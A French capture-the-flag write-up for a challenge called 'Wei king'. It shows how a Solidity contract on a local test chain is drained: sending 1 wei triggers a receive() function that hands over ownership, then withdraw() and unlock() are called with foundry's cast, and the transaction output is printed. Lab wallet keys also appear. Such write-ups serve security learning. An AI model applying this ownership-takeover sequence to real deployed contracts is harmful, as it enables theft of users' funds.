# Wei king

>  Videz ce contrat !
>  Connectez-vous à l'instance, récupérez votre wallet sur `/info`,
>  Exploitez le contrat puis demandez le flag sur `/flag`.

On récupère en premier lieu ce qu'il nous faut dans `/info`:
```json
{
    "rpc":"/rpc",
    "chain_id":31337,
    "contract":"0xa7Ce7311af49Cd8c84890902698F650d93B9a664",
    "player_address":"0xa236BCF5D770e50FE4eEa08a299558eef7E467b6",
    "player_private_key":"e26f7c51cfe182345ac5f672d4dc14f54f755d18b386b9d7d50b037ebbd7fb6c"
}
```

Après lecture du code source, on voit qu'il faut que le contrat soit vide pour que `isSolved()` retourne `true`.

On repère rapidement que la méthode `withdraw()` permet de retirer l'argent du contrat. Seulement, elle est utilisable uniquement par l'adresse noté en tant qu'`owner` du contrat.

Dans un premier temps, on peut vérifier la valeur de plusieurs éléments du contrat :
- le solde du contrat
- l'owner du contrat

```bash
$ CONTRACT=0xde8C10f86af86d5a67e705234a4CBB7Fd1B26443                          
$ KEY=038c337521bfec63534b44a3ba1870fb5f6c2a13396941610e59e672b0915de0
$ RPC=http://127.0.0.1:8000/rpc             
$
$ cast balance $CONTRACT --rpc-url $RPC       
100000000
$ cast call $CONTRACT "owner()(address)" --rpc-url $RPC
0x5A28550563E387D0D69B863962Ab51ca82DC364b
```

On voit que le solde n'est pas nul et que nous ne sommes pas l'`owner` du contrat, on ne peut donc pas déclencher directement `isSolved()`.

## L'exploit

Après analyse du code source, on s'aperçoit que la méthode `receive()` donne la propriété du contrat à celui qui l'appel.

Alors on essaye de l'invoquer : 
```bash
$ cast send $CONTRACT "receive()" --rpc-url $RPC --private-key=$KEY

Error: Failed to estimate gas: server returned an error response: error code 3: execution reverted, data: "0x"
```
... mais cela échoue.

Après une rapide recherche sur internet, on comprend que `receive()` n'est pas une méthode classique, elle est appelée automatiquement par solidity lorsqu'un contrat reçoit des tokens sans données. Alors on tente :

```bash
$ cast send $CONTRACT --value 1 --rpc-url $RPC --private-key=$KEY

blockHash            0x8b88fd6f0c96016fdb41fbab0619b6e76dff0fc3e3d3181b3aa9a6002c4c7673
blockNumber          2
contractAddress      
cumulativeGasUsed    26189
effectiveGasPrice    1877860767
from                 0x1DeC532160B16661b96Ae472b3Ca9219194aaACa
gasUsed              26189
logs                 []
logsBloom            0x00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000
root                 
status               1 (success)
transactionHash      0xcbacfd01903ffc19160360fd5f8a3280af7ec9a0dd13b4846121391b8f0b998b
transactionIndex     0
type                 2
blobGasPrice         1
blobGasUsed          
to                   0xde8C10f86af86d5a67e705234a4CBB7Fd1B26443

$ cast call $CONTRACT "owner()(address)" --rpc-url $RPC            
0x1DeC532160B16661b96Ae472b3Ca9219194aaACa
```

Et nous voila `owner` !

Plus qu'a vider le contrat et appeler `unlock()` :
```bash
$ cast send $CONTRACT "withdraw()" --rpc-url $RPC --private-key=$KEY

blockHash            0xf7caadc08fccd6f4b11c716419445733af97eea1719624f0ebf6afb46f2a9fee
blockNumber          3
contractAddress      
cumulativeGasUsed    30494
effectiveGasPrice    1768319757
from                 0x1DeC532160B16661b96Ae472b3Ca9219194aaACa
gasUsed              30494
logs                 []
logsBloom            0x00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000
root                 
status               1 (success)
transactionHash      0xdc09af160362b85e1d20148ad4910e7da208a94414c31319a9666434ba8ba11f
transactionIndex     0
type                 2
blobGasPrice         1
blobGasUsed          
to                   0xde8C10f86af86d5a67e705234a4CBB7Fd1B26443

$ cast send $CONTRACT "unlock()" --rpc-url $RPC --private-key=$KEY

blockHash            0xe44d1c3a6ab0eed9c7cd4149647f907d6ba2c475317e89d1edc4727bb377ef65
blockNumber          4
contractAddress      
cumulativeGasUsed    26362
effectiveGasPrice    1672475031
from                 0x1DeC532160B16661b96Ae472b3Ca9219194aaACa
gasUsed              26362
logs                 []
logsBloom            0x00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000
root                 
status               1 (success)
transactionHash      0x8ce4b114efa94ba863d6627edbef18dbfe1e4f6b9170cf4aaf8207d53d82f2ed
transactionIndex     0
type                 2
blobGasPrice         1
blobGasUsed          
to                   0xde8C10f86af86d5a67e705234a4CBB7Fd1B26443
```

Il nous reste plus qu'a réclamer le flag sur /flag.